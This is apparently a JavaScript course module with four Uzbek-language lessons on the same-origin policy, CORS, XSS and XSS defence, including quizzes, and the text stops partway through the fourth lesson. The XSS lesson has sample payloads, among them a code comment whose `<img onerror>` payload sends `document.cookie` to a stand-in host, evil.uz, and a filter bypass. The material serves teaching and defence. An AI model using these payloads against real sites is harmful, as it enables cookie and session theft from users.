// Web security, lessons 1-4 (Same-origin policy, CORS, XSS, XSS defence). English terms are followed by
// their Uzbek translation in parentheses.
module.exports = ({ lesson, ch, fill, order }) => {
  /* 1 */
  lesson({
    title: 'Same-origin policy',
    intro: "Origin nima, brauzer qaysi so'rovlarni bloklaydi va qaysilariga ruxsat beradi, postMessage xavfsizligi.",
    theory: {
      analogy: { icon: '🏢', title: "Ko'p qavatli biznes markaz", text: "Har bir ofisning kaliti faqat o'z eshigini ochadi. Boshqa ofisga xat tashlash (so'rov yuborish) mumkin, lekin uning javoblar papkasini ochib o'qish mumkin emas. Brauzer — markaz qorovuli: sahifa faqat o'z origin idagi javoblarni o'qiy oladi." },
      sections: [
        { heading: 'Origin (kelib chiqish manzili) nima?', text: "Origin uch qismdan iborat: scheme (protokol) + host (domen) + port. `https://shop.uz` va `https://shop.uz:443` — bitta origin (443 HTTPS ning standart porti). `http://shop.uz` — boshqa origin (protokol boshqa), `https://api.shop.uz` — boshqa origin (host boshqa), `https://shop.uz:8443` — boshqa origin (port boshqa). Yo'l (`/cart`), query va `#hash` origin ga kirmaydi." },
        { table: { head: ['Manzil', '`https://shop.uz/a` bilan', 'Sabab'], rows: [['https://shop.uz/b?x=1', 'Bir xil origin', "Faqat yo'l va query farq qiladi"], ['http://shop.uz/a', 'Boshqa origin', 'Scheme boshqa'], ['https://www.shop.uz/a', 'Boshqa origin', 'Host boshqa (subdomen ham boshqa host)'], ['https://shop.uz:8080/a', 'Boshqa origin', 'Port boshqa']] } },
        { heading: 'SOP (bir xil kelib chiqish siyosati) nimani bloklaydi?', text: "Same-origin policy brauzerning asosiy himoyasi: bitta origin dagi skript boshqa origin javobini **o'qiy olmaydi**. `fetch('https://bank.uz/balance')` so'rovi yuboriladi, lekin javobni JavaScript ko'ra olmaydi (CORS ruxsati bo'lmasa). Boshqa origin dagi iframe ning `document` iga kirish, uning localStorage, cookie lariga tegish ham taqiqlangan." },
        { heading: "Nimaga ruxsat bor?", text: "Embedding (sahifaga joylash) ruxsat: `<img>`, `<script src>`, `<link rel=stylesheet>`, `<video>`, `<iframe>` boshqa origin dan yuklanadi. Forma yuborish va link orqali o'tish ham ruxsat. Muhim: SOP **yuborishni** emas, **o'qishni** to'xtatadi. Shuning uchun CSRF hujumi (boshqa sayt nomidan so'rov yuborish) SOP bo'lsa ham ishlaydi." },
        { code: { lang: 'js', text: "// https://evil.uz sahifasidagi kod\nfetch('https://bank.uz/api/me', { credentials: 'include' })\n  .then((r) => r.json())   // so'rov BORADI, cookie ham ketadi\n  .catch(() => {});        // lekin javobni o'qish CORS xatosi bilan to'xtaydi" } },
        { heading: 'postMessage — xavfsiz aloqa kanali', text: "Turli origin dagi oynalar (iframe, popup) bir-biriga `win.postMessage(data, targetOrigin)` bilan xabar yuboradi. Ikki qoida: yuborishda `targetOrigin` ga `'*'` emas, aniq origin yozing (aks holda oyna boshqa saytga o'tib ketgan bo'lsa, xabar unga ketadi); qabul qilishda `event.origin` ni doim tekshiring, chunki istalgan sayt sizga xabar yubora oladi." },
        { code: { lang: 'js', text: "window.addEventListener('message', (event) => {\n  if (event.origin !== 'https://pay.uz') return; // begona xabarni tashlab yuboramiz\n  handlePayment(event.data);\n});\npayFrame.contentWindow.postMessage({ amount: 5000 }, 'https://pay.uz');" } },
        { callout: { kind: 'warn', text: "`target=\"_blank\"` bilan ochilgan begona sahifa eski brauzerlarda `window.opener` orqali sizning oynangizni boshqa manzilga yo'naltira oladi (tabnabbing). Zamonaviy brauzerlar `_blank` ga avtomatik `noopener` qo'yadi, lekin tashqi linklarga `rel=\"noopener noreferrer\"` yozish odat bo'lib qolgan." } },
      ],
      recap: ['Origin = scheme + host + port; yo\'l va query kirmaydi.', "SOP boshqa origin javobini o'qishni bloklaydi, yuborishni emas.", "img, script, css, forma, link — ruxsat etilgan.", "postMessage: aniq targetOrigin va event.origin tekshiruvi."],
    },
    defs: [
      ['Origin (kelib chiqish manzili)', "scheme, host va port uchligi; brauzer xavfsizligining asosiy birligi."],
      ['Same-origin policy (bir xil kelib chiqish siyosati)', "skript faqat o'z origin idagi ma'lumotni o'qiy olishi haqidagi brauzer qoidasi."],
      ['Cross-origin (boshqa kelib chiqishli)', "origin lari farq qiladigan ikki manzil o'rtasidagi so'rov yoki aloqa."],
      ['Embedding (sahifaga joylash)', "boshqa manbadagi rasm, skript yoki uslubni teg orqali yuklash; SOP bunga ruxsat beradi."],
    ],
    life: [['📮', 'Pochta qutisi', "Istalgan odam qo'shningizning qutisiga xat tashlay oladi, lekin qutini ochib, ichidagini o'qiy olmaydi. SOP ham so'rov yuborishga to'sqinlik qilmaydi, faqat javobni o'qishni to'xtatadi."]],
    practice: [{ title: 'Origin solishtirish', text: "Brauzer konsolida `new URL('https://shop.uz:443/a').origin` va `new URL('http://shop.uz/a').origin` ni chiqaring, farqini tushuntiring." }, { title: 'CORS xatosini ko\'rish', text: "Istalgan saytda konsoldan `fetch('https://example.com')` qiling va Network tabida so'rov ketganini, Console da esa javob bloklanganini kuzating." }],
    items: [
      ch("Qaysi manzil `https://shop.uz/cart` bilan bir xil origin?", "https://shop.uz:443/orders?id=7", ["http://shop.uz/cart", "https://www.shop.uz/cart", "https://shop.uz:8443/orders?id=7"], "443 — HTTPS ning standart porti, yo'l va query origin ga kirmaydi. Qolganlarida scheme, host yoki port boshqa."),
      ch("`https://api.shop.uz` va `https://shop.uz` haqida qaysi gap to'g'ri?", "Ular turli origin", ["Ular bitta origin, domen bir xil", "Ular bitta origin, scheme bir xil", "Port yozilmasa ular bitta origin"], "Subdomen ham host ning bir qismi, host farq qilsa origin boshqa."),
      ch("evil.uz sahifasi `fetch('https://bank.uz/api/me', { credentials: 'include' })` qildi, bank.uz CORS ruxsati bermaydi. Nima bo'ladi?", "So'rov ketadi, javobni o'qib bo'lmaydi", ["So'rov umuman yuborilmaydi", "Javob o'qiladi, cookie ketmaydi", "Brauzer sahifani darhol yopib, xato ko'rsatadi"], "SOP o'qishni bloklaydi. So'rov serverga yetib boradi — shuning uchun server tomonda ham himoya kerak."),
      ch("SOP ga qaramay qaysi amal boshqa origin bilan ishlaydi?", "`<img src>` bilan rasm joylash", ["Boshqa iframe ning DOM ini o'qish", "fetch javobini JSON qilib o'qish", "Boshqa origin localStorage ini o'qish"], "Embedding ruxsat etilgan: rasm ko'rinadi, lekin skript uning piksellarini (CORS siz) o'qiy olmaydi."),
      ch("Quyidagi handler da qanday xavf bor?", "Istalgan sayt buyruq yubora oladi", ["postMessage faqat bir xil origin da ishlaydi", "event.data doim bo'sh keladi", "Xavf yo'q, brauzer origin ni o'zi tekshiradi"], "event.origin tekshirilmagan, shuning uchun har qanday oyna `{ action: 'logout' }` yuborib, amalni bajartira oladi.", "window.addEventListener('message', (e) => {\n  if (e.data.action === 'logout') logout();\n});"),
      ch("`frame.contentWindow.postMessage(token, '*')` nimasi bilan xavfli?", "Iframe begona saytga o'tsa, token o'shanga ketadi", ["'*' faqat matn yuborishga ruxsat beradi", "Token avtomatik shifrlanmay qoladi", "Brauzer '*' ni sintaksis xatosi deb bilib, xabarni tashlaydi"], "targetOrigin aniq yozilsa, brauzer xabarni faqat o'sha origin dagi hujjatga yetkazadi."),
      ch("`http://localhost:3000` va `http://localhost:5173` haqida qaysi gap to'g'ri?", "Turli origin, port farq qiladi", ["Bitta origin, host bir xil", "Bitta origin, localhost istisno", "Origin ni faqat domen belgilaydi"], "Port ham origin qismi. Shuning uchun dev da frontend va backend o'rtasida CORS yoki proxy kerak bo'ladi."),
      ch("Nega SOP CSRF hujumini to'xtata olmaydi?", "SOP so'rov yuborishni bloklamaydi", ["CSRF faqat bir xil origin da ishlaydi", "SOP faqat GET so'rovlarga qo'llanadi", "Cookie lar SOP dan tashqarida saqlanadi"], "Forma yoki fetch so'rovi cookie bilan birga serverga yetadi; hujumchiga javob kerak emas, amalning bajarilishi yetarli."),
      fill("Origin uch qismdan iborat: scheme, host va ____.", 'port', "Masalan `https://shop.uz:8443` da port 8443, standart HTTPS porti esa 443.", ['Port', 'PORT']),
      fill("Xabar qabul qilganda yuboruvchini tekshirish uchun `event.____` xususiyati ishlatiladi.", 'origin', "`event.origin` — xabarni yuborgan hujjatning origin i, u bilan ishonchli manzilni solishtiring."),
      order("postMessage bilan xavfsiz xabar almashish tartibi", ["aniq targetOrigin bilan yuborish", "message hodisasini tinglash", "event.origin ni tekshirish", "event.data ni ishlatish"], "Avval xabar faqat kerakli origin ga yuboriladi, qabul qiluvchi esa ma'lumotdan oldin yuboruvchini tekshiradi."),
    ],
  });

  /* 2 */
  lesson({
    title: 'CORS',
    intro: "Cross-Origin Resource Sharing: simple va preflight so'rovlar, Access-Control-* sarlavhalari, credentials va keng tarqalgan xatolar.",
    theory: {
      analogy: { icon: '🎫', title: 'Mehmonlar ro\'yxati', text: "Klubga kirishda qo'riqchi (brauzer) mehmonlar ro'yxatiga (server javobidagi Access-Control-Allow-Origin) qaraydi. Ismingiz ro'yxatda bo'lsa, ichkariga — javobni o'qishga — ruxsat. Ro'yxatni qo'riqchi emas, klub egasi (server) yozadi." },
      sections: [
        { heading: 'CORS nima?', text: "CORS (Cross-Origin Resource Sharing — boshqa origin bilan resurs almashish) — server SOP ni yumshatishi uchun mexanizm. Server javobga `Access-Control-Allow-Origin: https://app.uz` sarlavhasini qo'shsa, brauzer `https://app.uz` dagi skriptga javobni o'qishga ruxsat beradi. CORS ni **brauzer** tekshiradi: curl yoki Postman uni umuman e'tiborga olmaydi, shuning uchun CORS — serverni himoya qilish vositasi emas." },
        { heading: "Simple request (oddiy so'rov)", text: "Metod GET, HEAD yoki POST bo'lsa va faqat safelisted (ruxsat etilgan) sarlavhalar ishlatilsa (Accept, Accept-Language, Content-Language, Content-Type faqat `text/plain`, `multipart/form-data` yoki `application/x-www-form-urlencoded`), brauzer so'rovni darhol yuboradi va javobdagi `Access-Control-Allow-Origin` ni tekshiradi." },
        { heading: "Preflight (oldindan so'rov)", text: "PUT, DELETE, PATCH, `Content-Type: application/json` yoki `Authorization` kabi maxsus sarlavha bo'lsa, brauzer avval `OPTIONS` so'rovini yuboradi: `Access-Control-Request-Method` va `Access-Control-Request-Headers`. Server ruxsat bersa, asosiy so'rov ketadi. `Access-Control-Max-Age` preflight natijasini keshlaydi." },
        { code: { lang: 'http', text: "OPTIONS /api/orders HTTP/1.1\nOrigin: https://app.uz\nAccess-Control-Request-Method: DELETE\nAccess-Control-Request-Headers: authorization\n\nHTTP/1.1 204 No Content\nAccess-Control-Allow-Origin: https://app.uz\nAccess-Control-Allow-Methods: GET, POST, DELETE\nAccess-Control-Allow-Headers: authorization, content-type\nAccess-Control-Max-Age: 600\nVary: Origin" } },
        { heading: 'Credentials (cookie bilan so\'rov)', text: "`fetch(url, { credentials: 'include' })` cookie ni ham yuboradi. Bunda server `Access-Control-Allow-Credentials: true` qaytarishi va `Access-Control-Allow-Origin` ga `*` emas, aniq origin yozishi shart. `*` + credentials — brauzer javobni bloklaydi." },
        { heading: 'Xavfli sozlamalar', text: "1) Kelgan `Origin` ni tekshirmasdan qaytarish (reflect) + credentials — har qanday sayt foydalanuvchi ma'lumotini o'qiydi. 2) `origin.includes('shop.uz')` yoki `endsWith('shop.uz')` — `evilshop.uz` va `shop.uz.evil.io` ham o'tib ketadi. 3) `null` origin ga ruxsat — sandbox iframe va `file://` sahifalar `Origin: null` yuboradi. Faqat aniq ro'yxat (allowlist) ishlating va `Vary: Origin` qo'shing, aks holda CDN boshqa origin uchun javobni keshlab qo'yadi." },
        { code: { lang: 'js', text: "const ALLOWED = new Set(['https://app.uz', 'https://admin.app.uz']);\nfunction cors(req, res) {\n  const origin = req.headers.origin;\n  if (ALLOWED.has(origin)) {\n    res.setHeader('Access-Control-Allow-Origin', origin);\n    res.setHeader('Access-Control-Allow-Credentials', 'true');\n  }\n  res.setHeader('Vary', 'Origin');\n}" } },
        { callout: { kind: 'tip', text: "Dev da CORS bilan kurashmaslik uchun Vite `server.proxy` ishlating: brauzer uchun so'rov bir xil origin ga ketadi, Vite uni backend ga uzatadi." } },
      ],
      recap: ['CORS — server beradigan ruxsat, uni brauzer tekshiradi.', "JSON, PUT/DELETE, Authorization — preflight (OPTIONS) chaqiradi.", "Credentials bilan `*` ishlamaydi, aniq origin kerak.", "Allowlist + Vary: Origin; includes/endsWith va null — xato."],
    },
    defs: [
      ['CORS (boshqa origin bilan resurs almashish)', "server sarlavhalari orqali boshqa origin skriptiga javobni o'qishga ruxsat berish mexanizmi."],
      ["Preflight (oldindan so'rov)", "asosiy so'rovdan oldin brauzer yuboradigan OPTIONS so'rovi."],
      ['Allowlist (ruxsat ro\'yxati)', "faqat aniq yozilgan qiymatlarga ruxsat beriladigan ro'yxat; denylist ning teskarisi."],
      ['Credentials (hisob ma\'lumotlari)', "so'rov bilan ketadigan cookie, HTTP auth yoki TLS sertifikati."],
    ],
    life: [['🏨', 'Mehmonxona resepsiyasi', "Resepshn xodimi (brauzer) sizga xona kalitini faqat bron ro'yxatida (CORS sarlavhasi) ismingiz bo'lsa beradi. Ro'yxatni mehmonxona (server) tuzadi — xodim o'zi qaror qilmaydi."]],
    practice: [{ title: 'Preflight ni ko\'rish', text: "DevTools Network da `Content-Type: application/json` bilan boshqa origin ga POST yuboring va undan oldin ketgan OPTIONS so'rovini toping." }, { title: 'Vite proxy', text: "`vite.config` da `/api` ni backend portiga proxy qiling va CORS xatosi yo'qolganini tekshiring." }],
    items: [
      ch("Qaysi so'rov preflight chaqiradi?", "POST, Content-Type: application/json", ["GET, faqat Accept sarlavhasi", "POST, Content-Type: text/plain; charset=utf-8", "HEAD, sarlavhalarsiz"], "application/json safelisted Content-Type larga kirmaydi, shuning uchun brauzer avval OPTIONS yuboradi."),
      ch("Server `Access-Control-Allow-Origin: *` qaytaradi, frontend `credentials: 'include'` bilan so'radi. Natija?", "Brauzer javobni bloklaydi", ["Hammasi ishlaydi, * hammaga ruxsat", "Cookie yuborilmaydi, javob o'qiladi", "Server 403 qaytarishga majbur"], "Credentials bilan aniq origin va `Access-Control-Allow-Credentials: true` kerak."),
      ch("CORS qaysi holatda himoya qilmaydi?", "Hujumchi curl bilan so'rov yuborsa", ["Begona sayt fetch bilan o'qisa", "Begona iframe javob o'qimoqchi bo'lsa", "Brauzerdagi XHR so'rovda"], "CORS ni faqat brauzer bajaradi. Server ma'lumotini himoya qilish uchun autentifikatsiya va ruxsat tekshiruvi kerak."),
      ch("Quyidagi tekshiruv qaysi origin ni xato bilan o'tkazib yuboradi?", "https://evilshop.uz", ["https://shop.uz", "https://api.shop.uz", "Hech birini o'tkazmaydi"], "`endsWith('shop.uz')` `evilshop.uz` ga ham mos keladi. Aniq ro'yxat yoki `.shop.uz` bilan tugash + to'liq host tekshiruvi kerak.", "function allowed(origin) {\n  return new URL(origin).hostname.endsWith('shop.uz');\n}"),
      ch("Nega CORS javobiga `Vary: Origin` qo'shiladi?", "Kesh har origin uchun alohida bo'lishi uchun", ["Preflight ni o'chirish uchun", "Cookie ni shifrlash uchun", "Bir xil so'rovlarni tezroq qaytarish uchun keshlash"], "Aks holda CDN `app.uz` uchun javobni keshlab, boshqa origin ga ham shu sarlavha bilan berib yuborishi mumkin."),
      ch("Server kelgan Origin ni tekshirmay qaytaradi va credentials ga ruxsat beradi. Bu nimaga olib keladi?", "Har qanday sayt user ma'lumotini o'qiydi", ["Faqat GET so'rovlar ishlaydi", "Brauzer bunday javobni doim bloklab, xato beradi", "Preflight cheksiz takrorlanadi"], "Reflect qilingan origin + credentials — eng xavfli CORS sozlamasi: evil.uz ham ro'yxatda bo'lib qoladi."),
      ch("`Access-Control-Max-Age: 600` nima qiladi?", "Preflight natijasini 10 daqiqa keshlaydi", ["Javobning o'zini 10 daqiqa brauzer keshida saqlaydi", "Cookie ni 10 daqiqada o'chiradi", "So'rovga 600 ms limit qo'yadi"], "Qiymat soniyalarda, u faqat OPTIONS natijasiga tegishli."),
      ch("Nega `Origin: null` ga ruxsat berish xavfli?", "Sandbox iframe lar null yuboradi", ["null — faqat localhost ning origin i", "null origin dan so'rov kelmaydi", "Brauzer null ni bo'sh satr deb oladi"], "Hujumchi `<iframe sandbox>` ichidan so'rov yuborib, null origin bilan ruxsatni qo'lga kiritadi."),
      ch("Javob sarlavhasi `X-Total-Count` frontend da `res.headers.get()` bilan null qaytaryapti. Sabab?", "Expose-Headers da ko'rsatilmagan", ["Sarlavha nomida katta harf bor", "fetch faqat body ni beradi", "Bu sarlavha preflight talab qiladi"], "Boshqa origin javobida faqat safelisted sarlavhalar o'qiladi, qolganlari `Access-Control-Expose-Headers` da sanalishi kerak."),
      fill("Preflight so'rovi qaysi HTTP metodi bilan yuboriladi? (katta harflar bilan)", 'OPTIONS', "Brauzer `OPTIONS` bilan metod va sarlavhalarga ruxsat so'raydi.", ['options']),
      fill("Cookie bilan CORS so'rov uchun server qaytaradigan sarlavha: `Access-Control-Allow-____: true`", 'Credentials', "Bu sarlavha bo'lmasa, brauzer credentials bilan kelgan javobni skriptga bermaydi.", ['credentials']),
      order("Preflight bilan so'rov tartibi", ["brauzer OPTIONS yuboradi", "server ruxsat sarlavhalarini qaytaradi", "brauzer asosiy so'rovni yuboradi", "javob Allow-Origin bilan tekshiriladi"], "Preflight muvaffaqiyatli bo'lsagina asosiy so'rov ketadi, keyin uning javobi ham tekshiriladi."),
    ],
  });

  /* 3 */
  lesson({
    title: 'XSS: qanday ishlaydi',
    intro: "Cross-site scripting turlari (stored, reflected, DOM-based), xavfli source va sink lar, oqibatlari.",
    theory: {
      analogy: { icon: '🎭', title: "Maktubga yashiringan buyruq", text: "Kotib (brauzer) kelgan maktublarni ovoz chiqarib o'qiydi va unda \"seyfni och\" deb yozilsa, bajaradi. Hujumchi maktubga oddiy matn o'rniga buyruq yozib yuboradi. XSS — foydalanuvchi matni kod sifatida bajarilishi." },
      sections: [
        { heading: 'XSS nima?', text: "XSS (Cross-Site Scripting — saytlararo skript) — hujumchi kiritgan matn sahifaga HTML yoki JS sifatida tushib, **sizning sayt origin ingizda** bajarilishi. Bu skript sizning sahifangiz huquqiga ega: cookie (HttpOnly bo'lmasa), localStorage dagi token, sahifadagi har qanday ma'lumot, foydalanuvchi nomidan so'rov yuborish. SOP bu yerda yordam bermaydi — kod allaqachon \"ichkarida\"." },
        { table: { head: ['Turi', 'Payload qayerda', 'Misol'], rows: [['Stored (saqlangan)', "Server bazasida", "Izohga `<img src=x onerror=...>` yozildi, uni ko'rgan har bir kishida ishlaydi"], ['Reflected (qaytarilgan)', 'URL da, server javobiga qaytadi', '`/search?q=<script>...` — server qidiruv so\'zini HTML ga qo\'yadi'], ['DOM-based', 'Brauzerda, server ko\'rmaydi', '`el.innerHTML = location.hash.slice(1)`']] } },
        { heading: 'Source (manba) va sink (cho\'kma)', text: "Source — hujumchi boshqara oladigan qiymat: `location.search`, `location.hash`, `document.referrer`, `postMessage` ma'lumoti, API dan kelgan foydalanuvchi matni. Sink — matnni kod qilib bajaradigan joy: `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `document.write`, `eval`, `new Function`, satr bilan `setTimeout`, `href`/`src` ga `javascript:` URL. XSS = source dan sink ga tekshiruvsiz yo'l." },
        { code: { lang: 'js', text: "// DOM XSS: URL #hash dan to'g'ridan-to'g'ri innerHTML ga\nconst name = decodeURIComponent(location.hash.slice(1));\ngreeting.innerHTML = 'Salom, ' + name;\n// Hujum: https://site.uz/#<img src=x onerror=fetch('//evil.uz?c='+document.cookie)>\n\n// Xavfsiz: matn sifatida qo'yish\ngreeting.textContent = 'Salom, ' + name;" } },
        { heading: "`<script>` doim kerak emas", text: "`innerHTML` orqali qo'yilgan `<script>` teg bajarilmaydi, shuning uchun hujumchilar event handler (hodisa ishlovchisi) ishlatadi: `<img src=x onerror=...>`, `<svg onload=...>`, `<a href=\"javascript:...\">`. Kalit so'zlarni qora ro'yxat bilan to'sish (`replace('<script>', '')`) foydasiz: `<scr<script>ipt>`, katta-kichik harf, entity lar bilan aylanib o'tiladi." },
        { heading: 'Kontekst muhim', text: "Bir xil matn turli joyda turlicha xavfli: HTML tanasi (`<p>MATN</p>` — `<` xavfli), atribut (`value=\"MATN\"` — `\"` xavfli), URL (`href=\"MATN\"` — `javascript:` xavfli), `<script>` ichidagi JS satri (`'MATN'` — `'` va `</script>` xavfli). Shuning uchun himoya kontekstga qarab tanlanadi (keyingi dars)." },
        { callout: { kind: 'warn', text: "`eval`, `new Function` va `setTimeout('kod satri')` ga foydalanuvchi ma'lumoti tushmasin. JSON uchun faqat `JSON.parse`." } },
      ],
      recap: ["XSS — foydalanuvchi matni sizning origin ingizda kod bo'lib bajarilishi.", 'Stored, reflected va DOM-based turlari bor.', 'Source → sink yo\'lini toping: innerHTML, eval, javascript: URL.', "Qora ro'yxat bilan filtrlash ishlamaydi; kontekstga mos kodlash kerak."],
    },
    defs: [
      ['XSS (saytlararo skript)', "begona kodning sizning sahifangiz origin ida bajarilishiga olib keladigan zaiflik."],
      ['Payload (zararli yuk)', "hujumchi kiritgan va bajarilishi kerak bo'lgan matn yoki kod."],
      ["Sink (cho'kma)", "kelgan satrni HTML yoki JS sifatida talqin qiladigan API (innerHTML, eval ...)."],
      ['Source (manba)', "hujumchi o'zgartira oladigan ma'lumot: URL qismlari, postMessage, foydalanuvchi kiritgan matn."],
    ],
    life: [['📢', 'Radioboshlovchi va SMS', "Boshlovchi tinglovchilarning SMS larini efirda o'qiydi. Kimdir \"Hozir efirni o'chiring\" deb yozsa va texnik buni buyruq deb bajarsa — bu XSS. Himoya: kelgan SMS doim faqat o'qiladigan matn."]],
    practice: [{ title: 'Sink izlash', text: "O'z loyihangizda `innerHTML`, `dangerouslySetInnerHTML`, `eval`, `document.write` so'zlarini qidiring va har biriga qayerdan ma'lumot kelishini yozing." }, { title: 'DOM XSS demo', text: "Lokal HTML faylda `innerHTML = location.hash` qiling, `#<img src=x onerror=alert(1)>` bilan oching, so'ng `textContent` ga almashtirib qayta sinang." }],
    items: [
      ch("Izohlar bazaga saqlanib, har bir mehmonga ko'rsatiladi. Izohdagi `<img src=x onerror=...>` ishlab ketdi. Bu XSS ning qaysi turi?", 'Stored XSS', ['Reflected XSS', 'DOM-based XSS', 'CSRF hujumi'], "Payload serverda saqlanadi va uni ko'rgan har bir foydalanuvchida ishlaydi — eng xavfli turi."),
      ch("Quyidagi kodda zaiflik bormi?", "Bor, DOM-based XSS", ["Yo'q, hash serverga yuborilmaydi", "Yo'q, decodeURIComponent tozalaydi", "Bor, lekin faqat Reflected XSS"], "`#hash` hujumchi boshqaradigan source, innerHTML esa sink. Server bu payload ni umuman ko'rmaydi.", "const q = decodeURIComponent(location.hash.slice(1));\nresult.innerHTML = 'Siz qidirdingiz: ' + q;"),
      ch("`el.innerHTML = '<script>alert(1)</script>'` bajarildi. Nima bo'ladi?", "Script teg bajarilmaydi", ["alert darhol chiqadi", "Brauzer konsolga xato tashlaydi", "Sahifa qayta yuklanadi"], "innerHTML orqali qo'shilgan script ishlamaydi, lekin `<img onerror>` kabi handlerlar ishlaydi — shuning uchun innerHTML baribir xavfli."),
      ch("XSS orqali hujumchi nimani qila OLMAYDI?", "HttpOnly cookie qiymatini o'qish", ["localStorage dagi tokenni o'qish", "User nomidan API so'rov yuborish", "Sahifadagi ma'lumotni o'zgartirish"], "HttpOnly cookie JS ga ko'rinmaydi. Lekin hujumchi uni o'qimasdan ham so'rov yubora oladi — cookie avtomatik ketadi."),
      ch("Filtr `<script>` so'zini o'chirib tashlaydi. Qaysi payload uni aylanib o'tadi?", "<svg onload=alert(1)>", ["<script>alert(1)</script>", "&lt;b&gt;salom&lt;/b&gt;", "alert(1)"], "Qora ro'yxat hamma variantni bilolmaydi: event handler li teglarda script so'zi umuman yo'q."),
      ch("Qaysi API sink HISOBLANMAYDI?", 'textContent', ['innerHTML', 'insertAdjacentHTML', 'document.write'], "textContent satrni faqat matn tuguni qilib qo'yadi, HTML sifatida talqin qilmaydi."),
      ch("Qidiruv sahifasi `/search?q=...` dagi so'zni server HTML ga tozalamasdan qo'yadi. Hujumchi nima qiladi?", "Payload li linkni qurbonga yuboradi", ["Serverga payload ni saqlaydi", "Faqat o'z brauzerida, o'z akkauntida ishlata oladi", "Hech narsa, q serverda qoladi"], "Reflected XSS: payload URL da, qurbon linkni bossagina ishlaydi — shuning uchun phishing bilan birga ishlatiladi."),
      ch("`<a href={user.website}>` da qaysi qiymat XSS ga olib keladi?", "javascript:alert(document.domain)", ["https://site.uz/search?q=<b>salom</b>", "mailto:ali@site.uz", "/profile?id=5"], "href kontekstida xavf — `javascript:` scheme. HTML belgilarni kodlash buni to'xtatmaydi, scheme ni tekshirish kerak."),
      ch("`setTimeout('render(' + userInput + ')', 100)` ni qanday xavfsiz qilish kerak?", "Funksiya uzatish: () => render(x)", ["userInput ni trim qilib, qo'shtirnoqqa o'rash", "Vaqtni 0 ga tushirish", "Qo'shtirnoqqa o'rash"], "Satr bilan setTimeout ichkarida eval qiladi. Funksiya uzatilsa, ma'lumot kod bo'lib bajarilmaydi."),
      fill("Matnni HTML sifatida emas, faqat matn sifatida qo'yadigan xususiyat: `el.____ = text`", 'textContent', "`textContent` (yoki `innerText`) foydalanuvchi matni uchun xavfsiz.", ['innerText']),
      fill("Server ko'rmaydigan, faqat brauzerdagi JS da yuzaga keladigan XSS turi: ____-based XSS", 'DOM', "DOM-based XSS da payload ko'pincha `#hash` da bo'ladi va serverga umuman yetib bormaydi.", ['dom']),
      order("Stored XSS hujumi qanday kechadi", ["hujumchi izohga payload yozadi", "server izohni bazaga saqlaydi", "qurbon sahifani ochadi", "payload qurbon brauzerida bajariladi"], "Saqlangan payload sahifani ochgan har bir kishida ishga tushadi."),
    ],
  });

  /* 4 */
  lesson({
    title: 'XSS himoyasi',
    intro: "Kontekstga mos kodlash, textContent, React ning avtomatik escaping i, sanitizatsiya (DOMPurify), URL tekshiruvi va Trusted Types.",
    theory: {
      analogy: { icon: '🧤', title: 'Laboratoriya qo\'lqopi', text: "Kimyogar har bir moddaga mos himoya ishlatadi: kislotaga bir xil qo'lqop, olovga boshqa. XSS himoyasi ham shunday: HTML matniga, atributga, URL ga va JS satriga har xil kodlash kerak." },
      sections: [
        { heading: 'Asosiy qoida: ma\'lumot — kod emas', text: "Eng yaxshi himoya — foydalanuvchi matnini umuman HTML qilib talqin qilmaslik: `textContent`, `setAttribute` (lekin href/src emas), `document.createElement`. Agar satr yasab HTML qurish shart bo'lsa, har bir qiymat **output encoding** (chiqishda kodlash) dan o'tadi: `&` → `&amp;`, `<` → `&lt;`, `>` → `&gt;`, `\"` → `&quot;`, `'` → `&#39;`. `&` birinchi almashtiriladi, aks holda kodlangan belgilar ikki marta buziladi." },
        { code: { lang: 'js', text: "const escapeHtml = (s) => String(s)\n  .replace(/&/g, '&amp;')\n  .replace(/</g, '&lt;')\n  .replace(/>/g, '&gt;')\n  .replace(/\"/g, '&quot;')\n  .replace(/'/g, '&#39;');\n\nlist.innerHTML = items.map((t) => '<li>' + escapeHtml(t) + '</li>').join('');" } },
        { heading: 'React va freymvorklar', text: "React `{value}` ni avtomatik escape qiladi — `<b>` matn bo'lib ko'rinadi. Lekin uch joy xavfli bo'lib qoladi: `dangerouslySetInnerHTML={{ __html: x }}`, `href={x}` / `src={x}` dagi `javascript:` URL (React faqat ogohlantiradi), va `ref.current.innerHTML`. Vue da `v-html`, Angular da `[innerHTML]` + `bypassSecurityTrust*` ham shunday." },
        { heading: 'Sanitizatsiya (tozalash)', text: "Foydalanuvchi haqiqiy HTML yuborishi kerak bo'lsa (matn muharriri, markdown), uni DOMPurify kabi kutubxona bilan **allowlist** (ruxsat ro'yxati) asosida tozalang: ruxsat etilgan teglar va atributlar qoladi, `on*` handlerlar, `<script>`, `javascript:` URL lar olib tashlanadi. O'zingiz regex bilan sanitizer yozmang — HTML parse qilish qoidalari juda murakkab." },
        { code: { lang: 'jsx', text: "import DOMPurify from 'dompurify';\n\nfunction Comment({ html }) {\n  const clean = DOMPurify.sanitize(html, { ALLOWED_TAGS: ['b', 'i', 'a', 'p'] });\n  return <div dangerouslySetInnerHTML={{ __html: clean }} />;\n}" } },
        { heading: 'URL larni tekshirish', text: "Foydalanuvchi bergan link uchun scheme allowlist: faqat `http:`, `https:`, `mailto:`. Tekshiruvni `new URL(href, location.origin).protocol` bilan qiling — u ` JaVaScRiPt:`, tab va bo'sh joyli variantlarni ham to'g'ri aniqlaydi. Ochiq yo'naltirish (open redirect, `?next=//evil.uz`) ham shu yo'l bilan to'xtatiladi: faqat o'z origin ingizdagi manzillarga ruxsat." },
        { heading: 'Qo\'shimcha qatlamlar', text: "Defense in depth (ko'p qatlamli himoya): CSP (6-dars) inline skriptlarni to'sadi; Trusted Types (`require-trusted-types-for 'script'`) innerHTML ga oddiy satr berishni taqiqlab, faqat policy dan o'tgan qiymatlarni qabul qiladi; HttpOnly cookie XSS bo'lsa ham sessiya tokenini o'g'irlatmaydi." },
        { callout: { kind: 'tip', text: "Kodlash chiqishda (render qilishda) bajariladi, kirishda emas: bazada asl matn saqlansin, aks holda u JSON, PDF yoki mobil ilovada `&lt;` bo'lib buzilib ko'rinadi." } },
      ],
      recap: ['Avval textContent va DOM API; satr bilan HTML — kodlash bilan.', "& birinchi kodlanadi; kontekstga mos usul tanlang.", 'React escape qiladi, lekin dangerouslySetInnerHTML va href xavfli.', "HTML kerak bo'lsa — DOMPurify, URL uchun scheme allowlist."],
    },
    defs: [
      ['Output encoding (chiqishda kodlash)', "maxsus belgilarni kontekstga mos xavfsiz ko'rinishga (masalan `&lt;`) aylantirish."],
      ['Sanitization (tozalash)', "HTML dan ruxsat etilmagan teg va atributlarni olib tashlash."],
